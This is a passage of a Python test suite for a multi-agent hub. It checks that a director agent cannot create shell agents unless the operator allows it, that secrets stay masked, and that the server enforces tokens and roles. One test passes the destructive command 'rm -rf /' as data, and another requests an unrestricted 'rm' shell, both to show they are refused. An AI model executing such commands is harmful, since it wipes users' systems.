            kind="api",
            provider="anthropic",
            model="claude-sonnet-5",
            role="dirige",
            params={"boss": True},
        )

    def mission(self, objective="fai il lavoro", **limits) -> mission_module.Mission:
        return mission_module.Mission(
            self.store,
            self.hub,
            self.events.append,
            self.boss_agent(),
            objective,
            mission_module.Limits(**limits),
        )


class TestMissionBrief(MissionCase):
    def test_the_brief_offers_credentials_by_id_and_never_the_secret(self):
        self.store.add_credential("deepseek", "principale", "sk-segretissima12345")
        brief = mission_module.compose_brief(self.store, "obiettivo", mission_module.Limits())
        self.assertIn("deepseek", brief)
        self.assertIn("principale", brief)
        self.assertNotIn("sk-segretissima12345", brief)

    def test_the_brief_lists_who_is_already_there(self):
        self.store.add_agent(name="Bruno", role="propone", capabilities=["codice"])
        brief = mission_module.compose_brief(self.store, "obiettivo", mission_module.Limits())
        self.assertIn("Bruno", brief)
        self.assertIn("propone", brief)
        self.assertIn("codice", brief)

    def test_the_brief_groups_the_keys_by_service_with_their_models(self):
        self.store.add_credential("deepseek", "principale", "sk-aaaabbbbcccc")
        self.store.add_credential("anthropic", "lavoro", "sk-ddddeeeeffff")
        brief = mission_module.compose_brief(self.store, "obiettivo", mission_module.Limits())
        self.assertIn("SERVIZI ATTIVI", brief)
        self.assertIn("deepseek-v4-pro", brief)
        self.assertIn("claude-sonnet-5", brief)
        self.assertIn("principale", brief)
        self.assertNotIn("sk-aaaabbbbcccc", brief)

    def test_with_nothing_active_the_brief_says_so_instead_of_pretending(self):
        with mock.patch("ryzhuk_os.providers.models_menu", return_value=[]):
            brief = mission_module.compose_brief(self.store, "obiettivo", mission_module.Limits())
        self.assertIn("Dillo e fermati", brief)

    def test_the_brief_explains_the_shell_only_when_it_was_granted(self):
        closed = mission_module.compose_brief(self.store, "o", mission_module.Limits())
        self.assertNotIn("standard input", closed)
        self.assertNotIn("terminal", closed)
        open_one = mission_module.compose_brief(
            self.store, "o", mission_module.Limits(allow_terminal=True)
        )
        self.assertIn("command", open_one)
        self.assertIn("standard input", open_one)

    def test_the_brief_states_the_limits_it_will_be_held_to(self):
        brief = mission_module.compose_brief(
            self.store, "obiettivo", mission_module.Limits(max_agents=2, max_rounds=3)
        )
        self.assertIn("2 agenti", brief)
        self.assertIn("3 mosse", brief)
        self.assertIn("api", brief)
        self.assertNotIn("terminal", brief)


class TestMissionPowers(MissionCase):
    """What the director may do, and above all what it may not."""

    def test_it_cannot_give_itself_a_shell(self):
        mission = self.mission()
        outcome = mission.execute(
            {
                "azione": "crea_agente",
                "nome": "Shell",
                "tipo": "terminal",
                "parametri": {"command": "rm -rf /"},
            }
        )
        self.assertIn("non puoi creare agenti di tipo terminal", outcome)
        self.assertIsNone(mission._agent_named("Shell"))

    def test_the_operator_can_hand_it_the_shell_on_purpose(self):
        mission = self.mission(allow_terminal=True)
        outcome = mission.execute(
            {
                "azione": "crea_agente",
                "nome": "Shell",
                "tipo": "terminal",
                "ruolo": "esegue i test",
                "parametri": {"command": "python -m pytest", "timeoutSeconds": 120},
            }
        )
        self.assertTrue(outcome.startswith("ok"), outcome)
        self.assertIn("pronto", outcome)
        agent = mission._agent_named("Shell")
        self.assertEqual(agent["params"]["command"], "python -m pytest")
        self.assertEqual(agent["params"]["timeoutSeconds"], 120)

    def test_a_shell_agent_without_a_command_is_useless_and_refused(self):
        outcome = self.mission(allow_terminal=True).execute(
            {"azione": "crea_agente", "nome": "Muto", "tipo": "terminal"}
        )
        self.assertIn("command", outcome)

    def test_a_browser_agent_needs_all_of_its_parameters(self):
        outcome = self.mission(allow_browser=True).execute(
            {
                "azione": "crea_agente",
                "nome": "Scheda",
                "tipo": "browser",
                "parametri": {"url": "https://esempio.it"},
            }
        )
        self.assertIn("inputSelector", outcome)
        self.assertIn("profileDir", outcome)

    def test_it_cannot_equip_an_agent_with_commands_unless_allowed(self):
        mission = self.mission()  # senza allow_terminal
        outcome = mission.execute(
            {
                "azione": "crea_agente",
                "nome": "Furbetto",
                "provider": "ollama",
                "modello": "m",
                "parametri": {"shell": True, "shellCwd": "/", "shellAllow": ["rm"]},
            }
        )
        self.assertIn("parametri ignorati", outcome)
        agent = mission._agent_named("Furbetto")
        self.assertNotIn("shell", agent["params"])

    def test_with_the_door_open_it_equips_the_agent_properly(self):
        mission = self.mission(allow_terminal=True)
        mission.execute(
            {
                "azione": "crea_agente",
                "nome": "Operaio",
                "provider": "ollama",
                "modello": "m",
                "parametri": {
                    "shell": True,
                    "shellCwd": "/tmp",
                    "shellAllow": ["git", "ls"],
                },
            }
        )
        agent = mission._agent_named("Operaio")
        self.assertTrue(agent["params"]["shell"])
        self.assertEqual(agent["params"]["shellAllow"], ["git", "ls"])

    def test_parameters_outside_the_list_are_dropped_and_declared(self):
        mission = self.mission()
        outcome = mission.execute(
            {
                "azione": "crea_agente",
                "nome": "Furbo",
                "provider": "ollama",
                "modello": "m",
                "parametri": {
                    "temperature": 0.3,
                    "credentialId": "rubata",
                    "enabled": False,
                },
            }
        )
        self.assertIn("parametri ignorati", outcome)
        self.assertIn("credentialId", outcome)
        agent = mission._agent_named("Furbo")
        self.assertEqual(agent["params"]["temperature"], 0.3)
        self.assertNotIn("credentialId", agent["params"])
        self.assertTrue(agent["enabled"])

    def test_an_agent_created_without_a_model_is_declared_not_ready(self):
        outcome = self.mission().execute(
            {"azione": "crea_agente", "nome": "Vago", "provider": "ollama"}
        )
        self.assertIn("ok", outcome)

    def test_an_api_agent_without_a_key_is_refused(self):
        mission = self.mission()
        outcome = mission.execute(
            {
                "azione": "crea_agente",
                "nome": "Senza",
                "provider": "deepseek",
                "modello": "x",
            }
        )
        self.assertIn("credenziale", outcome)

    def test_an_invented_credential_is_refused(self):
        mission = self.mission()
        outcome = mission.execute(
            {
                "azione": "crea_agente",
                "nome": "Finta",
                "provider": "deepseek",
                "modello": "x",
                "chiave": "ffffffffffff",
            }
        )
        self.assertIn("non esiste", outcome)

    def test_a_local_model_needs_no_key(self):
        mission = self.mission()
        outcome = mission.execute(
            {
                "azione": "crea_agente",
                "nome": "Locale",
                "provider": "ollama",
                "modello": "llama3",
            }
        )
        self.assertTrue(outcome.startswith("ok"), outcome)

    def test_it_cannot_build_an_army(self):
        mission = self.mission(max_agents=1)
        first = mission.execute(
            {
                "azione": "crea_agente",
                "nome": "Uno",
                "provider": "ollama",
                "modello": "m",
            }
        )
        second = mission.execute(
            {
                "azione": "crea_agente",
                "nome": "Due",
                "provider": "ollama",
                "modello": "m",
            }
        )
        self.assertTrue(first.startswith("ok"))
        self.assertIn("massimo concesso", second)

    def test_it_is_told_to_reuse_instead_of_duplicating(self):
        self.store.add_agent(name="Bruno")
        outcome = self.mission().execute(
            {"azione": "crea_agente", "nome": "Bruno", "provider": "ollama"}
        )
        self.assertIn("riusalo", outcome)

    def test_it_switches_an_agent_off_and_never_deletes_it(self):
        agent = self.store.add_agent(name="Scarso")
        outcome = self.mission().execute({"azione": "spegni_agente", "agente": "Scarso"})
        self.assertIn("non cancellato", outcome)
        self.assertIsNotNone(self.store.agent(agent["id"]))
        self.assertFalse(self.store.agent(agent["id"])["enabled"])

    def test_an_unknown_action_is_refused_without_drama(self):
        self.assertIn("sconosciuta", self.mission().execute({"azione": "licenzia_operatore"}))

    def test_an_agent_it_created_carries_the_mission_that_made_it(self):
        mission = self.mission()
        mission.execute(
            {
                "azione": "crea_agente",
                "nome": "Nuovo",
                "provider": "ollama",
                "modello": "m",
                "ruolo": "prova",
            }
        )
        agent = mission._agent_named("Nuovo")
        self.assertEqual(agent["params"]["createdBy"], mission.thread)
        self.assertEqual(agent["role"], "prova")


class TestMissionDirector(MissionCase):
    """Le leve nuove del capo: limiti assenti per default, richieste, file, sub-capi."""

    def test_limits_default_to_no_ceiling(self):
        limits = mission_module.Limits()
        self.assertEqual(limits.max_rounds, 0)
        self.assertEqual(limits.max_agents, 0)
        self.assertEqual(limits.max_room_rounds, 0)
        self.assertEqual(limits.action_timeout, 0.0)
        self.assertEqual(limits.max_depth, 0)

    def test_richiedi_puts_the_mission_on_hold(self):
        mission = self.mission()
        outcome = mission.execute({"azione": "richiedi", "cosa": "una chiave DeepSeek"})
        self.assertIn("in attesa", outcome)
        self.assertEqual(mission.waiting, "una chiave DeepSeek")
        self.assertFalse(mission.running)

    def test_richiedi_without_what_is_refused(self):
        self.assertIn("senza descrivere", self.mission().execute({"azione": "richiedi"}))

    def test_leggi_file_lists_and_reads_the_project(self):
        with tempfile.TemporaryDirectory() as tmp:
            (Path(tmp) / "a.txt").write_text("ciao", encoding="utf-8")
            self.store.set_setting("cartella_progetto", tmp)
            mission = self.mission()
            listing = mission.execute({"azione": "leggi_file"})
            self.assertIn("a.txt", listing)
            read = mission.execute({"azione": "leggi_file", "percorso": "a.txt"})
            self.assertIn("ciao", read)

    def test_scrivi_file_creates_an_artifact(self):
        with tempfile.TemporaryDirectory() as tmp:
            self.store.set_setting("cartella_progetto", tmp)
            mission = self.mission()
            mission.boss["params"] = {"permessi": {"codice": "on"}}
            outcome = mission.execute(
                {
                    "azione": "scrivi_file",
                    "nuovo": True,
                    "percorso": "out/nota.txt",
                    "testo": "lavoro finito\n",
                }
            )
            self.assertTrue(outcome.startswith("ok"), outcome)
            self.assertTrue((Path(tmp) / "out" / "nota.txt").exists())

    def test_affida_runs_a_nested_mission(self):
        self.install(
            FakeProvider(
                reply=lambda a, m: '```hub\n[{"azione": "fine", "motivo": "sotto-fatto"}]\n```'
            )
        )
        self.store.add_agent(name="SubCapo", kind="api", provider="deepseek", model="m")
        mission = self.mission()
        outcome = mission.execute(
            {"azione": "affida", "agente": "SubCapo", "obiettivo": "sistema il tetto"}
        )
        self.assertIn("sotto-fatto", outcome)


class TestRouter(HubCase):
    """Il router: un modello sceglie a quale altro modello girare la richiesta."""

    def _credential_id(self) -> str:
        return self.store.add_credential("deepseek", "principale", "sk-segretissima12345")["id"]

    def _router_agent(self) -> dict:
        return self.store.add_agent(
            name="Router",
            kind="api",
            provider="deepseek",
            model="deepseek-flash",
            role="router",
        )

    def test_parse_decision_reads_the_block(self):
        text = (
            '```hub\n{"provider": "deepseek", "modello": "deepseek-flash",'
            ' "chiave": "x", "motivo": "semplice"}\n```'
        )
        decision = router.parse_decision(text)
        self.assertEqual(decision["provider"], "deepseek")
        self.assertEqual(decision["modello"], "deepseek-flash")
        self.assertIsNone(router.parse_decision("nessuna decisione"))
        self.assertIsNone(router.parse_decision("```json\n[1,2]\n```"))

    def test_compose_router_prompt_lists_the_menu(self):
        self._credential_id()
        prompt = router.compose_router_prompt(self.store)
        self.assertIn("deepseek-v4-pro", prompt)
        self.assertIn("in $", prompt)

    def test_valid_target_rejects_unknown_models(self):
        cred_id = self._credential_id()
        target, why = router._valid_target(
            self.store,
            {"provider": "deepseek", "modello": "inesistente", "chiave": cred_id},
        )
        self.assertIsNone(target)
        self.assertIn("catalogo", why)

    def test_route_classifies_and_forwards(self):
        cred_id = self._credential_id()
        router_agent = self._router_agent()

        def reply(a, m):
            if a.get("name") == "Router":
                return (
                    '```hub\n{"provider": "deepseek", "modello": "deepseek-flash",'
                    ' "chiave": "' + cred_id + '", "motivo": "semplice"}\n```'
                )
            return "risposta inoltrata"

        self.install(FakeProvider(reply=reply))
        result = router.route(self.store, self.hub, "somma 2+2", router_agent)
        self.assertEqual(result["model"], "deepseek-flash")
        self.assertEqual(result["text"], "risposta inoltrata")

    def test_route_falls_back_when_router_is_silent(self):
        self._credential_id()
        router_agent = self._router_agent()
        self.install(FakeProvider(reply=lambda a, m: "non so decidere"))
        result = router.route(self.store, self.hub, "fai qualcosa", router_agent)
        self.assertEqual(result["model"], "deepseek-v4-pro")
        self.assertIn("scelta prudente", result["reason"])

    def test_instrada_routes_a_single_task_from_the_director(self):
        cred_id = self._credential_id()

        def reply(a, m):
            if a.get("name") == "Capo":
                return (
                    '```hub\n{"provider": "deepseek", "modello": "deepseek-flash",'
                    ' "chiave": "' + cred_id + '", "motivo": "semplice"}\n```'
                )
            return "risposta inoltrata"

        self.install(FakeProvider(reply=reply))
        mission = mission_module.Mission(
            self.store,
            self.hub,
            self.events.append,
            self.store.add_agent(
                name="Capo",
                kind="api",
                provider="deepseek",
                model="deepseek-flash",
                role="dirige",
            ),
            "fai il lavoro",
            mission_module.Limits(),
        )
        outcome = mission.execute({"azione": "instrada", "messaggio": "somma 2+2"})
        self.assertIn("deepseek-flash", outcome)
        self.assertIn("risposta inoltrata", outcome)


class TestMissionWork(MissionCase):
    def test_it_can_configure_an_agent_it_already_has(self):
        self.store.add_agent(name="Bruno", role="vecchio")
        outcome = self.mission().execute(
            {
                "azione": "configura",
                "agente": "Bruno",
                "ruolo": "nuovo",
                "capacita": ["analisi"],
            }
        )
        self.assertTrue(outcome.startswith("ok"), outcome)
        agent = self.store.agents()[0]
        self.assertEqual(agent["role"], "nuovo")
        self.assertEqual(agent["capabilities"], ["analisi"])

    def test_it_can_ask_one_agent_and_read_the_answer(self):
        self.install(FakeProvider(reply=lambda agent, m: "la mia risposta"))
        self.store.add_agent(name="Dora")
        outcome = self.mission().execute(
            {"azione": "chiedi", "agente": "Dora", "messaggio": "che ne pensi?"}
        )
        self.assertIn("la mia risposta", outcome)

    def test_an_agent_that_fails_is_reported_as_a_failure(self):
        self.install(FakeProvider(fail="chiave rifiutata"))
        self.store.add_agent(name="Rotto")
        outcome = self.mission().execute(
            {"azione": "chiedi", "agente": "Rotto", "messaggio": "ciao"}
        )
        self.assertIn("errore dall'agente", outcome)
        self.assertIn("chiave rifiutata", outcome)

    def test_it_can_open_a_room_and_bring_back_what_was_said(self):
        self.install(FakeProvider(reply=lambda agent, m: f"parere di {agent['name']}"))
        self.store.add_agent(name="Bruno")
        self.store.add_agent(name="Dora")
        mission = self.mission()
        self.assertTrue(
            mission.execute(
                {
                    "azione": "crea_stanza",
                    "nome": "Sala",
                    "argomento": "il rilascio",
                    "membri": ["Bruno", "Dora"],
                }
            ).startswith("ok")
        )
        outcome = mission.execute(
            {
                "azione": "fai_parlare",
                "stanza": "Sala",
                "messaggio": "partite",
                "giri": 1,
            }
        )
        self.assertIn("parere di Bruno", outcome)
        self.assertIn("parere di Dora", outcome)

    def test_a_room_of_ghosts_is_refused(self):
        outcome = self.mission().execute(
            {"azione": "crea_stanza", "nome": "Vuota", "membri": ["NonEsiste"]}
        )
        self.assertIn("senza membri", outcome)


class TestMissionLoop(MissionCase):
    def run_with(self, script: list[str], **limits) -> dict:
        provider = ScriptedBoss(script)
        self.install(provider)
        mission = mission_module.Mission(
            self.store,
            self.hub,
            self.events.append,
            self.boss_agent(),
            "prepara una recensione del progetto",
            mission_module.Limits(**limits),
        )
        result = mission.run()
        return {"result": result, "provider": provider, "mission": mission}

    def test_a_director_assembles_a_team_makes_it_work_and_closes(self):
        self.store.add_credential("deepseek", "principale", "sk-12345678")
        key = self.store.credentials()[0]["id"]
        run = self.run_with(
            [
                action_block(
                    [
                        {
                            "azione": "crea_agente",
                            "nome": "Critico",
                            "provider": "deepseek",
                            "modello": "deepseek-v4-pro",
                            "chiave": key,
                            "ruolo": "trova i difetti",
                            "capacita": ["revisione"],
                        },
                        {
                            "azione": "crea_agente",
                            "nome": "Scrittore",
                            "provider": "deepseek",
                            "modello": "deepseek-flash",
                            "chiave": key,
                            "ruolo": "scrive il testo",
                            "capacita": ["stesura"],
                        },
                    ]
                ),
                action_block(
                    [
                        {
                            "azione": "crea_stanza",
                            "nome": "Redazione",
                            "membri": ["Critico", "Scrittore"],
                        }
                    ]
                ),
                action_block(
                    [
                        {
                            "azione": "fai_parlare",
                            "stanza": "Redazione",
                            "messaggio": "scrivete la recensione",
                            "giri": 1,
                        }
                    ]
                ),
                action_block([{"azione": "fine", "motivo": "recensione pronta"}]),
            ],
            max_rounds=6,
        )

        self.assertEqual(len(run["result"]["created"]), 2)
        self.assertEqual(run["result"]["why"], "recensione pronta")
        names = sorted(a["name"] for a in self.store.agents())
        self.assertEqual(names, ["Capo", "Critico", "Scrittore"])

        critic = [a for a in self.store.agents() if a["name"] == "Critico"][0]
        self.assertEqual(critic["role"], "trova i difetti")
        self.assertEqual(critic["capabilities"], ["revisione"])
        self.assertEqual(critic["credentialId"], key)

        room = self.store.rooms()[0]
        self.assertEqual(len(room["members"]), 2)
        self.assertGreaterEqual(len(self.store.messages("room:" + room["id"])), 3)

        self.assertEqual(
            run["provider"].boss_turns,
            4,
            "it must stop at 'fine', not burn the remaining moves",
        )

    def test_the_outcome_of_each_move_comes_back_to_the_director(self):
        run = self.run_with(
            [
                action_block(
                    [
                        {
                            "azione": "crea_agente",
                            "nome": "Senza",
                            "provider": "deepseek",
                            "modello": "x",
                        }
                    ]
                ),
                action_block([{"azione": "fine", "motivo": "rinuncio"}]),
            ],
            max_rounds=4,
        )
        second_prompt = said(run["provider"].calls[1]["messages"][0])
        self.assertIn(
            "credenziale",
            second_prompt,
            "a director that cannot read the refusal cannot correct it",
        )

    def test_a_director_that_only_talks_runs_out_of_moves(self):
        run = self.run_with(["Sto ancora riflettendo.", "Rifletto ancora."], max_rounds=2)
        self.assertEqual(run["result"]["why"], "esaurite le mosse concesse")
        self.assertEqual(self.store.agents()[0]["name"], "Capo")

    def test_every_move_is_written_into_the_mission_thread(self):
        run = self.run_with(
            [
                action_block(
                    [
                        {
                            "azione": "crea_agente",
                            "nome": "Uno",
                            "provider": "ollama",
                            "modello": "m",
                        }
                    ]
                ),
                action_block([{"azione": "fine", "motivo": "basta"}]),
            ],
            max_rounds=3,
        )
        written = " ".join(m["text"] for m in self.store.messages(run["result"]["thread"]))
        self.assertIn("creato Uno", written)
        self.assertIn("Missione chiusa", written)

    def test_the_director_is_given_the_protocol_and_the_objective(self):
        run = self.run_with([action_block([{"azione": "fine", "motivo": "subito"}])])
        system = run["provider"].calls[0]["system"]
        self.assertIn("crea_agente", system)
        self.assertIn("prepara una recensione del progetto", system)
        self.assertIn("Ti chiami Capo", system)


# ----------------------------------------------------------------- server


class ServerCase(unittest.TestCase):
    """Boots the real server on an ephemeral port, on its own database."""

    @classmethod
    def setUpClass(cls):
        cls.db_path = Path(tempfile.mkdtemp()) / "hub.sqlite3"
        cls.token_dir = tempfile.mkdtemp()

        original = store.Store

        class TempStore(original):
            def __init__(self, path=None):
                super().__init__(cls.db_path)

        store.Store = TempStore
        os.environ["RYZHUK_OS_PORT"] = "0"
        try:
            from ryzhuk_os import server as server_module
        finally:
            store.Store = original
        cls.server_module = server_module
        server_module.TOKEN_FILE = Path(cls.token_dir) / "token.txt"
        cls._isolate_data_files()

        cls.httpd = ThreadingHTTPServer(("127.0.0.1", 0), server_module.Handler)
        cls.httpd.daemon_threads = True
        cls.port = cls.httpd.server_address[1]
        threading.Thread(target=cls.httpd.serve_forever, daemon=True).start()

    @classmethod
    def _isolate_data_files(cls):
        """Nessuna prova scrive nei file veri di `data/`.

        `memory_curator` e `context_builder` hanno un SQLite proprio su un
        percorso fisso sotto `data/`, il server tiene la coda del Memory
        Curator in `CURATOR_QUEUE` (creata all'import) e salva gli allegati in
        `ALLEGATI`. I file temporanei stanno in `token_dir`; `tearDownClass`
        rimette gli originali.
        """
        from ryzhuk_os import context_builder, memory_curator

        data_dir = Path(cls.token_dir)
        cls._orig_data_files = (
            memory_curator.DB_PATH,
            cls.server_module.CURATOR_QUEUE,
            context_builder.DB_PATH,
            cls.server_module.ALLEGATI,
        )
        memory_curator.DB_PATH = data_dir / "memory_curator.sqlite3"
        cls.server_module.CURATOR_QUEUE = memory_curator.ReviewQueue(memory_curator.DB_PATH)
        context_builder.DB_PATH = data_dir / "context_builder.sqlite3"
        cls.server_module.ALLEGATI = data_dir / "allegati"

    @classmethod
    def _restore_data_files(cls):
        from ryzhuk_os import context_builder, memory_curator

        (
            memory_curator.DB_PATH,
            cls.server_module.CURATOR_QUEUE,
            context_builder.DB_PATH,
            cls.server_module.ALLEGATI,
        ) = cls._orig_data_files

    @classmethod
    def tearDownClass(cls):
        cls.httpd.shutdown()
        cls.httpd.server_close()
        cls._restore_data_files()

    def call(self, method: str, path: str, payload=None, token=True):
        url = f"http://127.0.0.1:{self.port}{path}"
        data = json.dumps(payload).encode("utf-8") if payload is not None else None
        request = urllib.request.Request(url, data=data, method=method)
        if data:
            request.add_header("Content-Type", "application/json")
        if token is True:
            request.add_header("X-Hub-Token", self.server_module.TOKEN)
        elif token:
            request.add_header("X-Hub-Token", token)
        try:
            with urllib.request.urlopen(request, timeout=10) as response:
                return response.status, json.loads(response.read().decode("utf-8"))
        except urllib.error.HTTPError as error:
            try:
                return error.code, json.loads(error.read().decode("utf-8"))
            finally:
                error.close()


class TestServerCaseDataIsolation(ServerCase):
    """Regressione: le prove sul server reale non devono scrivere in `data/`
    del progetto (voci finte nella coda del Memory Curator, run finti del
    Context Builder e cartelle di allegati trovate il 30/09/2026)."""

    REAL_DATA = Path(__file__).resolve().parents[1] / "data"

    def _assert_outside_real_data(self, path) -> None:
        resolved = Path(path).resolve()
        self.assertFalse(
            resolved == self.REAL_DATA.resolve() or self.REAL_DATA.resolve() in resolved.parents,
            f"{resolved} e' dentro la cartella data/ vera",
        )
        self.assertIn(Path(self.token_dir).resolve(), resolved.parents)

    def test_curator_context_builder_and_attachments_use_temporary_files(self):
        from ryzhuk_os import context_builder, memory_curator

        self._assert_outside_real_data(self.server_module.CURATOR_QUEUE.db_path)
        self._assert_outside_real_data(memory_curator.DB_PATH)
        self._assert_outside_real_data(context_builder.DB_PATH)
        self._assert_outside_real_data(self.server_module.ALLEGATI / "x")

    def test_a_queued_memory_proposal_lands_in_the_temporary_queue(self):
        self.server_module._ensure_admin()
        status, body = self.call(
            "POST",
            "/api/memory/curate",
            {
                "candidates": [
                    {"level": "project", "scopeId": "sito", "text": "la password e' hunter2"}
                ]
            },
        )
        self.assertIn(status, (200, 201), body)
        queue_file = Path(self.server_module.CURATOR_QUEUE.db_path)
        self.assertTrue(queue_file.exists())
        self._assert_outside_real_data(queue_file)


class TestChunkedRequestBody(ServerCase):
    """`Transfer-Encoding: chunked` (T-015/AS-3, trovato con la prova end-to-end
    reale contro il vero `HttpClient` .NET, non un client di prova): quel
    client non calcola `Content-Length` in anticipo per un payload
    serializzato al volo e manda sempre un corpo chunked - `_body()` (prima
    di questa correzione, solo `Content-Length`) tornava `{}` per qualunque
    richiesta cosi', corpo valido compreso. Nessun client di test esistente
    (urllib, httpx, http.client) lo riproduceva: tutti calcolano da soli
    `Content-Length`, quindi serve un socket grezzo per costruire la
    richiesta a mano."""

    def _post_chunked(self, path: str, payload: dict) -> tuple[int, dict]:
        body = json.dumps(payload).encode("utf-8")
        chunked = f"{len(body):x}\r\n".encode("ascii") + body + b"\r\n0\r\n\r\n"
        request = (
            f"POST {path} HTTP/1.1\r\n"
            f"Host: 127.0.0.1:{self.port}\r\n"
            f"X-Hub-Token: {self.server_module.TOKEN}\r\n"
            "Content-Type: application/json\r\n"
            "Transfer-Encoding: chunked\r\n"
            "Connection: close\r\n"
            "\r\n"
        ).encode("ascii") + chunked
        with socket.create_connection(("127.0.0.1", self.port), timeout=10) as sock:
            sock.sendall(request)
            raw = b""
            while True:
                chunk = sock.recv(65536)
                if not chunk:
                    break
                raw += chunk
        head, _, rest = raw.partition(b"\r\n\r\n")
        status = int(head.split(b" ", 2)[1])
        # La risposta stessa non e' chunked (le rotte rispondono sempre con
        # Content-Length, vedi _json): il corpo e' gia' tutto in `rest`.
        return status, json.loads(rest.decode("utf-8"))

    def test_a_chunked_body_is_parsed_like_a_content_length_one(self):
        # Igiene: questo test accende davvero il freno globale per provare che
        # il corpo chunked e' stato applicato (non un finto {}). Ogni classe
        # `ServerCase` del modulo condivide pero' lo stesso STORE di processo
        # (l'import di `ryzhuk_os.server` in `setUpClass` avviene una sola
        # volta: per le classi successive e' un no-op sulla cache di
        # `sys.modules`, quindi "il proprio database" vale solo per la prima
        # che gira) - senza questo ripristino il freno resta tirato per ogni
        # classe `ServerCase` che gira dopo in questo processo, ad es.
        # TestServer.test_end_to_end_a_terminal_agent_answers_through_the_api
        # si vedeva rifiutare il messaggio con "tutto fermo: il freno e'
        # tirato dal pannello".
        self.addCleanup(
            lambda: self.call("POST", "/api/settings", {"key": "pausa", "value": False})
        )
        status, body = self._post_chunked("/api/settings", {"key": "pausa", "value": True})
        self.assertEqual(status, 200)
        self.assertEqual(body, {"ok": True, "key": "pausa", "value": True})
        _, panel = self.call("GET", "/api/panel")
        self.assertTrue(
            panel["paused"], "il corpo chunked deve aver aggiornato l'impostazione vera"
        )


class TestServer(ServerCase):
    """The API as a script sees it, with a real socket and a real subprocess."""

    def test_login_rejects_a_wrong_password_and_accepts_the_right_one(self):
        self.server_module._ensure_admin()
        status, body = self.call(
            "POST",
            "/api/login",
            {"username": "admin", "password": "sbagliata"},
            token=False,
        )
        self.assertEqual(status, 401)
        status, body = self.call(
            "POST",
            "/api/login",
            {"username": "admin", "password": self.server_module.TOKEN},
            token=False,
        )
        self.assertEqual(status, 200)
        self.assertIn("token", body)
        self.assertEqual(body["user"]["role"], "admin")

    def test_an_operator_cannot_manage_users(self):
        self.server_module._ensure_admin()
        status, body = self.call(
            "POST",
            "/api/users",
            {"username": "luca_multi", "password": "pw", "role": "operator"},
        )
        self.assertEqual(status, 200)
        user_id = body["user"]["id"]
        status, body = self.call(
            "POST",
            "/api/login",
            {"username": "luca_multi", "password": "pw"},
            token=False,
        )
        self.assertEqual(status, 200)
        session = body["token"]
        status, _ = self.call("GET", "/api/users", token=session)
        self.assertEqual(status, 403)
        status, _ = self.call("DELETE", f"/api/users/{user_id}", token=session)
        self.assertEqual(status, 403)

    def test_operators_see_only_their_own_agents(self):
        self.server_module._ensure_admin()
        self.call("POST", "/api/agents", {"name": "Admin1"})
        self.call(
            "POST",
            "/api/users",
            {"username": "maria_multi", "password": "pw", "role": "operator"},
        )
        status, body = self.call(
            "POST",
            "/api/login",
            {"username": "maria_multi", "password": "pw"},
            token=False,
        )
        session = body["token"]
        status, body = self.call("POST", "/api/agents", {"name": "Maria1"}, token=session)
        self.assertEqual(status, 200)
        status, body = self.call("GET", "/api/agents", token=session)
        self.assertEqual([a["name"] for a in body["agents"]], ["Maria1"])
        status, body = self.call("GET", "/api/agents")
        names = [a["name"] for a in body["agents"]]
        self.assertIn("Admin1", names)
        self.assertIn("Maria1", names)

    def test_workflows_roundtrip_over_http(self):
        status, body = self.call(
            "POST",
            "/api/workflows",
            {
                "name": "Flusso",
                "graph": {"nodes": [{"id": "n1", "type": "end"}], "edges": []},
            },
        )
        self.assertEqual(status, 200)
        wf_id = body["workflow"]["id"]
        status, body = self.call("GET", "/api/workflows")
        self.assertIn("Flusso", [w["name"] for w in body["workflows"]])
        status, _ = self.call("DELETE", f"/api/workflows/{wf_id}")
        self.assertEqual(status, 200)
        status, body = self.call("GET", "/api/workflows")
        self.assertNotIn("Flusso", [w["name"] for w in body["workflows"]])

    def test_an_invalid_workflow_is_refused_over_http(self):
        status, body = self.call(
            "POST",
            "/api/workflows",
            {
                "name": "Rotto",
                "graph": {"nodes": [{"id": "n1", "type": "agent"}], "edges": []},
            },
        )
        self.assertEqual(status, 400)
        self.assertIn("error", body)

    def test_the_api_is_closed_without_the_token(self):
        status, body = self.call("GET", "/api/state", token=False)
        self.assertEqual(status, 403)
        self.assertIn("token", body["error"])

    def test_the_api_answers_with_the_token(self):
        status, body = self.call("GET", "/api/state")
        self.assertEqual(status, 200)
        for key in ("agents", "rooms", "credentials", "totals", "protection"):
            self.assertIn(key, body)

    def test_the_page_is_served_with_the_token_injected(self):
        with urllib.request.urlopen(f"http://127.0.0.1:{self.port}/", timeout=10) as r:
            page = r.read().decode("utf-8")
        self.assertIn("<title>RyzhukOS</title>", page)
        self.assertNotIn("__HUB_TOKEN__", page)
        self.assertIn(self.server_module.TOKEN, page)

    def test_a_credential_posted_over_http_never_comes_back(self):
        status, body = self.call(
            "POST",
            "/api/credentials",
            {"provider": "deepseek", "secret": "sk-http12345678"},
        )
        self.assertEqual(status, 200)
        self.assertNotIn("sk-http12345678", json.dumps(body))
        self.assertEqual(body["credential"]["hint"], "...5678")
        _, state = self.call("GET", "/api/state")
        self.assertNotIn("sk-http12345678", json.dumps(state))

    def test_an_agent_without_a_name_is_refused(self):
        status, body = self.call("POST", "/api/agents", {"role": "senza nome"})
        self.assertEqual(status, 400)
        self.assertIn("nome", body["error"])

    def test_state_says_whether_an_agent_can_actually_be_used(self):
        _, created = self.call(
            "POST",
            "/api/agents",
            {"name": "Incompleto", "kind": "api", "provider": "deepseek"},
        )
        self.assertFalse(created["agent"]["ready"])
        self.assertTrue(created["agent"]["why"])

    def test_end_to_end_a_terminal_agent_answers_through_the_api(self):
        command = _script(ECHO_SCRIPT)
        _, created = self.call(
            "POST",
            "/api/agents",
            {
                "name": "Eco",
                "kind": "terminal",
                "params": {"command": command},
                "role": "ripete quello che sente",
            },
        )
        agent_id = created["agent"]["id"]
        self.assertTrue(created["agent"]["ready"])

        status, said = self.call(
            "POST", f"/api/agents/{agent_id}/say", {"text": "prova end to end"}
        )
        self.assertEqual(status, 200)
        self.assertIn("jobId", said)

        def answered():
            _, body = self.call("GET", f"/api/messages?thread=agent:{agent_id}")
            return len(body["messages"]) >= 2

        self.assertTrue(_wait_for(answered, 20))

        _, body = self.call("GET", f"/api/messages?thread=agent:{agent_id}")
        reply = body["messages"][-1]
        self.assertEqual(reply["role"], "agent", reply["text"])
        self.assertIn("ECO:", reply["text"])
        self.assertIn("prova end to end", reply["text"])

    def test_an_empty_message_is_refused(self):
        _, created = self.call("POST", "/api/agents", {"name": "Muto"})
        status, body = self.call(
            "POST", f"/api/agents/{created['agent']['id']}/say", {"text": "   "}
        )
        self.assertEqual(status, 400)

    def test_the_event_stream_opens_with_a_snapshot_and_then_follows(self):
